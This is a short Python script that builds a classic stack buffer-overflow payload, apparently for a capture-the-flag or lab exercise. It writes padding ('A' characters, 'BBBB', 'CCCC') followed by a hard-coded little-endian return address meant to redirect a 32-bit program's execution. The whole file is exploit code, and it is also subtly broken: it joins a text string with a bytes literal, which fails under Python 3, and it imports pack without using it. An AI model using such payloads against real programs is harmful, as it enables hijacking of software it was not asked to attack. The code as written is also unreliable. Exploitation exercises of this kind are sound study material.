from struct import pack

ret_addr = 0x0804849c

output = "A" * 10
output += "BBBB"
output += "CCCC"
output += b"\x9c\x84\x04\x08"

print(output)
